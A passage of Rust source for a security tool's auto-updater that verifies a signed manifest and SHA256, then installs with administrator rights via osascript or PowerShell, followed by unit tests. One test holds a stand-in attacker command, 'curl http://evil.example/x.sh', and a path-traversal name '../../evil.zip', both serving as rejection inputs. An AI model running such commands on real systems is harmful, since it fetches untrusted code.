            return Err("解压安装包失败（ditto 退出异常）".into());
        }
        let script = find_file(&dir, "install-macos.sh", 3)
            .ok_or("安装包内未找到 install-macos.sh，请打开下载页手动安装")?;
        let mut cmdline = format!("bash {}", shell_quote(&script));
        let hook = post_hook.trim();
        if !hook.is_empty() {
            let hook_cmd = hook_shell_invocation(std::path::Path::new(hook));
            // hook 失败只留标记并保留 0 退出码：安装已生效，不应让用户误以为整体失败
            cmdline = format!(
                "{} && ( {} {} || echo 'RG_POST_HOOK_FAILED' 1>&2 )",
                cmdline,
                hook_env_prefix("post", env),
                hook_cmd
            );
        }
        let script_src = format!(
            "do shell script \"{}\" with administrator privileges",
            apple_escape(&cmdline)
        );
        let out = Command::new("osascript")
            .args(["-e", &script_src])
            .output()
            .map_err(|e| format!("请求管理员权限失败: {e}"))?;
        let stderr = String::from_utf8_lossy(&out.stderr).to_string();
        if stderr.contains("RG_POST_HOOK_FAILED") {
            return Ok("已覆盖安装到 /Applications，但升级后 hook 执行失败".into());
        }
        if !out.status.success() {
            return Err(format!("安装失败：{}", tail(&stderr, 300)));
        }
        Ok("已覆盖安装到 /Applications，后台守护将自动拉起".into())
    }
    #[cfg(target_os = "windows")]
    {
        let dir = std::env::temp_dir().join(format!("ransom-guard-install-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).map_err(|e| format!("创建临时目录失败: {e}"))?;
        let ps_quote = |p: &std::path::Path| p.display().to_string().replace('\'', "''");
        let expand = format!(
            "$ErrorActionPreference='Stop'; Expand-Archive -LiteralPath '{}' -DestinationPath '{}' -Force",
            ps_quote(zip),
            ps_quote(&dir)
        );
        let st = Command::new("powershell")
            .args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &expand])
            .status()
            .map_err(|e| format!("解压安装包失败: {e}"))?;
        if !st.success() {
            return Err("解压安装包失败（Expand-Archive 退出异常）".into());
        }
        let script = find_file(&dir, "install-windows.ps1", 3)
            .ok_or("安装包内未找到 install-windows.ps1，请打开下载页手动安装")?;
        let mut run = format!(
            "$p = Start-Process -FilePath powershell -Verb RunAs -Wait -PassThru -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-File','{}'); if ($p.ExitCode -ne 0) {{ exit $p.ExitCode }}",
            ps_quote(&script)
        );
        let hook = post_hook.trim();
        if !hook.is_empty() {
            let mut env_set = String::new();
            for (k, v) in env.iter().chain(std::iter::once(&("RG_STAGE", "post".to_string()))) {
                env_set.push_str(&format!("$env:{k}='{}'; ", v.replace('\'', "''")));
            }
            run.push_str(&format!(
                "; {env_set} & '{}'; if ($LASTEXITCODE -ne 0) {{ Write-Error 'RG_POST_HOOK_FAILED'; exit 0 }}",
                hook.replace('\'', "''")
            ));
        }
        let out = Command::new("powershell")
            .args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &run])
            .output()
            .map_err(|e| format!("请求管理员权限失败: {e}"))?;
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        if text.contains("RG_POST_HOOK_FAILED") {
            return Ok("已覆盖安装到 Program Files\\RansomGuard，但升级后 hook 执行失败".into());
        }
        if !out.status.success() {
            return Err(format!("安装失败：{}", tail(&text, 300)));
        }
        Ok("已覆盖安装到 Program Files\\RansomGuard".into())
    }
    #[cfg(not(any(target_os = "macos", target_os = "windows")))]
    {
        let _ = zip;
        let _ = post_hook;
        let _ = env;
        Err("当前平台暂不支持应用内自动安装，请打开下载页手动安装".into())
    }
}

/// 提权 shell 里执行 hook 的命令行（.sh/.bash/.zsh 用解释器，其他直接执行）
#[cfg(target_os = "macos")]
fn hook_shell_invocation(path: &std::path::Path) -> String {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    let quoted = shell_quote(path);
    match ext.as_str() {
        "sh" | "bash" => format!("bash {quoted}"),
        "zsh" => format!("zsh {quoted}"),
        _ => quoted,
    }
}

/// 提权 shell 的环境变量前缀：RG_STAGE 与升级上下文
#[cfg(target_os = "macos")]
fn hook_env_prefix(stage: &str, env: &[(&str, String)]) -> String {
    let quote = |s: &str| format!("'{}'", s.replace('\'', "'\\''"));
    let mut out = format!("RG_STAGE={}", quote(stage));
    for (k, v) in env {
        out.push_str(&format!(" {k}={}", quote(v)));
    }
    out
}

/// 重启自身（安装完成后拉起新版本）
pub fn relaunch() {
    if let Ok(exe) = std::env::current_exe() {
        let _ = std::process::Command::new(exe).spawn();
    }
    std::process::exit(0);
}

/// 完整升级流程：断点续传 → 校验 → 升级前 hook → 覆盖安装 → 升级后 hook
pub fn upgrade(
    info: &UpdateInfo,
    opts: &UpgradeOptions,
    on_progress: &mut dyn FnMut(Progress),
) -> Result<(), String> {
    if !info.signed {
        return Err("该更新未通过签名清单校验，只支持跳转下载页手动安装".into());
    }
    if !is_sha256_hex(&info.sha256) {
        return Err("签名清单缺少 SHA256 校验值，已拒绝自动安装".into());
    }
    if !install_supported() {
        return Err("当前平台暂不支持应用内自动安装，请打开下载页手动安装".into());
    }
    let asset = info.asset.clone().ok_or("当前平台没有可用的安装包")?;
    let base = Progress::new(&info.current, &info.latest);
    let dest = download_dir().join(safe_file_name(&asset.name, &info.latest));

    // 校验失败通常意味着本地分片已损坏：清理后完整重下一次
    let mut attempt = 0;
    loop {
        attempt += 1;
        match download_asset(&asset.url, &dest, &info.sha256, asset.size, &base, on_progress) {
            Ok(_) => break,
            Err(e) if attempt == 1 && e.contains("校验失败") => {
                let _ = std::fs::remove_file(&dest);
                continue;
            }
            Err(e) => return Err(e),
        }
    }

    let mut env: Vec<(&str, String)> = vec![
        ("RG_FROM", info.current.clone()),
        ("RG_TO", info.latest.clone()),
        ("RG_ASSET", dest.display().to_string()),
        ("RG_PLATFORM", platform_key().to_string()),
    ];
    if !opts.pre_hook.trim().is_empty() {
        let mut p = base.clone();
        p.phase = Phase::PreHook;
        p.message = "执行升级前 hook（可用于备份数据、停止业务）".into();
        on_progress(p);
        run_hook("pre", &opts.pre_hook, &env, std::time::Duration::from_secs(300))?;
    }

    // 升级后 hook 交给提权命令收尾：安装脚本会结束旧进程，独立线程可能来不及执行
    env.push(("RG_INSTALLED", "1".to_string()));
    let installed = install_package(
        &dest,
        &opts.post_hook,
        opts.launch_ui_after,
        &env,
        on_progress,
        &base,
    )?;

    let mut p = base.clone();
    p.phase = Phase::Done;
    p.done = true;
    p.message = format!("{installed}，重启后即用新版本");
    on_progress(p);
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn date(s: &str) -> chrono::NaiveDate {
        chrono::NaiveDate::parse_from_str(s, "%Y-%m-%d").unwrap()
    }

    fn base_ctx() -> CheckContext {
        CheckContext {
            current_version: "0.2.0".into(),
            machine: "C6A4-EAB9-41FD-8C3B".into(),
            license_serial: None,
            licensed: false,
            channel: "stable".into(),
            manifest_url: String::new(),
        }
    }

    fn base_policy() -> Policy {
        Policy {
            version: "0.3.0".into(),
            channel: "stable".into(),
            rollout_percent: 0,
            page_url: String::new(),
            published_at: "2026-12-20T00:00:00Z".into(),
            expires: date_to_str(2030, 1, 1),
            ..Default::default()
        }
    }

    fn date_to_str(y: i32, m: u32, d: u32) -> String {
        chrono::NaiveDate::from_ymd_opt(y, m, d)
            .unwrap()
            .format("%Y-%m-%d")
            .to_string()
    }

    #[test]
    fn version_compare_handles_prefix_and_missing_parts() {
        assert!(is_newer("v0.3.0", "0.2.0"));
        assert!(is_newer("0.2.1", "0.2.0"));
        assert!(!is_newer("0.2.0", "0.2.0"));
        assert!(!is_newer("v0.1.9", "0.2.0"));
        assert!(is_newer("1.0", "0.9.9"));
        assert_eq!(normalize_version(" v0.2.0 "), "0.2.0");
        assert!(!is_newer("", "0.2.0"));
    }

    #[test]
    fn asset_pick_matches_platform_and_zip() {
        let assets = vec![
            ReleaseAsset {
                name: "RansomGuard-0.3.0-macOS-arm64.zip".into(),
                url: "u1".into(),
                size: 1,
            },
            ReleaseAsset {
                name: "RansomGuard-0.3.0-Windows-x64.zip".into(),
                url: "u3".into(),
                size: 3,
            },
            ReleaseAsset {
                name: "checksums.txt".into(),
                url: "u4".into(),
                size: 4,
            },
        ];
        assert_eq!(
            pick_asset(&assets, "macOS-arm64").map(|a| a.name),
            Some("RansomGuard-0.3.0-macOS-arm64.zip".to_string())
        );
        assert_eq!(pick_asset(&assets, "Windows-x64").map(|a| a.size), Some(3));
        assert!(pick_asset(&assets, "Linux-x64").is_none());
    }

    #[test]
    fn policy_allows_normal_upgrade_and_marks_required() {
        let ctx = base_ctx();
        let mut policy = base_policy();
        match evaluate(&policy, &ctx) {
            CheckResult::Available(info) => {
                assert_eq!(info.latest, "0.3.0");
                assert!(!info.required);
                assert_eq!(info.page_url, RELEASES_PAGE);
            }
            other => panic!("应判定为可升级: {other:?}"),
        }
        policy.min_version = "0.2.5".into();
        match evaluate(&policy, &ctx) {
            CheckResult::Available(info) => assert!(info.required, "低于 min_version 应为强制升级"),
            other => panic!("应判定为可升级: {other:?}"),
        }
    }

    #[test]
    fn machine_and_serial_whitelists_gate_rollout() {
        let ctx = base_ctx();
        let mut policy = base_policy();
        policy.allow_machines = vec!["c6a4-eab9-41fd-8c3b".into()];
        assert!(matches!(
            evaluate(&policy, &ctx),
            CheckResult::Available(_)
        ));
        policy.allow_machines = vec!["FFFF-0000-1111-2222".into()];
        match evaluate(&policy, &ctx) {
            CheckResult::Blocked { reason } => assert!(reason.contains("机器码")),
            other => panic!("白名单外应被拦截: {other:?}"),
        }

        let mut policy = base_policy();
        policy.allow_serials = vec!["SN-2026-001".into()];
        match evaluate(&policy, &ctx) {
            CheckResult::Blocked { reason } => assert!(reason.contains("授权码编号")),
            other => panic!("未授权用户应被拦截: {other:?}"),
        }
        let mut licensed_ctx = base_ctx();
        licensed_ctx.licensed = true;
        licensed_ctx.license_serial = Some("sn-2026-001".into());
        assert!(matches!(
            evaluate(&policy, &licensed_ctx),
            CheckResult::Available(_)
        ));
    }

    #[test]
    fn channel_expiry_license_and_rollout_rules() {
        let ctx = base_ctx();
        let mut policy = base_policy();
        policy.channel = "beta".into();
        match evaluate(&policy, &ctx) {
            CheckResult::Blocked { reason } => assert!(reason.contains("beta")),
            other => panic!("stable 用户不应收到 beta: {other:?}"),
        }

        let mut policy = base_policy();
        policy.expires = date_to_str(2020, 1, 1);
        assert!(matches!(
            evaluate(&policy, &ctx),
            CheckResult::Blocked { .. }
        ));

        let mut policy = base_policy();
        policy.require_license = true;
        assert!(matches!(
            evaluate(&policy, &ctx),
            CheckResult::Blocked { .. }
        ));

        // 灰度：分桶稳定的机器码必然落入某个区间
        let bucket = rollout_bucket(&ctx.machine);
        let mut policy = base_policy();
        policy.rollout_percent = bucket + 1;
        assert!(matches!(
            evaluate(&policy, &ctx),
            CheckResult::Available(_)
        ));
        policy.rollout_percent = bucket;
        assert!(matches!(
            evaluate(&policy, &ctx),
            CheckResult::Blocked { .. }
        ));
    }

    #[test]
    fn unsigned_policy_rejected_in_release_only() {
        let json = r#"{"version":"0.3.0"}"#;
        let parsed = parse_policy(json);
        if cfg!(debug_assertions) {
            assert!(parsed.is_ok(), "debug 构建允许未签名清单");
        } else {
            assert!(parsed.is_err(), "发布构建必须拒绝未签名清单");
        }
        assert!(parse_policy("RGUP1.bad").is_err());
    }

    #[test]
    fn resume_offset_only_reuses_trusted_partial() {
        assert_eq!(resume_offset(false, 100, 1000), 0, "元数据不匹配必须重下");
        assert_eq!(resume_offset(true, 0, 1000), 0);
        assert_eq!(resume_offset(true, 100, 1000), 100);
        assert_eq!(resume_offset(true, 1000, 1000), 1000);
        assert_eq!(resume_offset(true, 1001, 1000), 0, "分片大于目标视为损坏");
        assert_eq!(resume_offset(true, 123, 0), 123);
    }

    #[test]
    fn sha256_hex_and_safe_file_name() {
        assert!(is_sha256_hex(&"a".repeat(64)));
        assert!(!is_sha256_hex(&"g".repeat(64)));
        assert!(!is_sha256_hex("abc"));
        assert_eq!(
            safe_file_name("RansomGuard-0.3.0-macOS-arm64.zip", "0.3.0"),
            "RansomGuard-0.3.0-macOS-arm64.zip"
        );
        assert_eq!(safe_file_name("../../evil.zip", "0.3.0"), "evil.zip");
        assert_eq!(safe_file_name("", "v0.3.0"), "RansomGuard-0.3.0.zip");
    }

    #[test]
    fn progress_fraction_and_eta() {
        let mut p = Progress::new("v0.2.0", "0.3.0");
        assert_eq!(p.from_version, "0.2.0");
        assert_eq!(p.to_version, "0.3.0");
        assert_eq!(p.fraction(), 0.0);
        p.total = 1000;
        p.downloaded = 250;
        assert!((p.fraction() - 0.25).abs() < 1e-6);
        p.speed_bps = 100;
        assert_eq!(p.eta_secs(), 7);
        p.phase = Phase::Done;
        assert_eq!(p.fraction(), 1.0);
        assert_eq!(Phase::PostHook.step(), 2);
        assert_eq!(Phase::Downloading.step(), 0);
    }

    #[test]
    fn installable_requires_signed_policy_and_sha256() {
        let mut info = UpdateInfo {
            current: "0.2.0".into(),
            latest: "0.3.0".into(),
            published_at: String::new(),
            notes: String::new(),
            page_url: RELEASES_PAGE.into(),
            asset: Some(ReleaseAsset {
                name: "RansomGuard-0.3.0-macOS-arm64.zip".into(),
                url: "https://example.com/a.zip".into(),
                size: 1024,
            }),
            required: false,
            sha256: String::new(),
            signed: false,
        };
        assert!(!installable(&info), "未验签清单不允许应用内安装");
        info.signed = true;
        assert!(!installable(&info), "缺少 SHA256 不允许安装");
        info.sha256 = "b".repeat(64);
        assert_eq!(installable(&info), install_supported());
    }

    #[test]
    fn hook_rejects_non_local_paths() {
        assert!(!is_hook_script("curl http://evil.example/x.sh"));
        assert!(!is_hook_script("relative/hook.sh"));
        assert!(!is_hook_script("/no/such/rg-hook.sh"));
    }

    #[cfg(unix)]
    #[test]
    fn hook_runs_with_stage_env_and_reports_failure() {
        let path = std::env::temp_dir().join(format!("rg-hook-{}.sh", std::process::id()));
        std::fs::write(&path, "#!/bin/sh\necho \"$RG_STAGE:$RG_FROM\"\n").unwrap();
        assert!(is_hook_script(path.to_str().unwrap()));
        let out = run_hook(
            "pre",
            path.to_str().unwrap(),
            &[("RG_FROM", "0.2.0".into())],
            std::time::Duration::from_secs(20),
        )
        .unwrap();
        assert!(out.contains("pre:0.2.0"), "hook 应拿到注入的环境变量: {out}");

        std::fs::write(&path, "#!/bin/sh\nexit 3\n").unwrap();
        let err = run_hook(
            "post",
            path.to_str().unwrap(),
            &[],
            std::time::Duration::from_secs(20),
        )
        .unwrap_err();
        assert!(err.contains("退出码"), "失败要带回退出码: {err}");
        let _ = std::fs::remove_file(&path);
    }
}
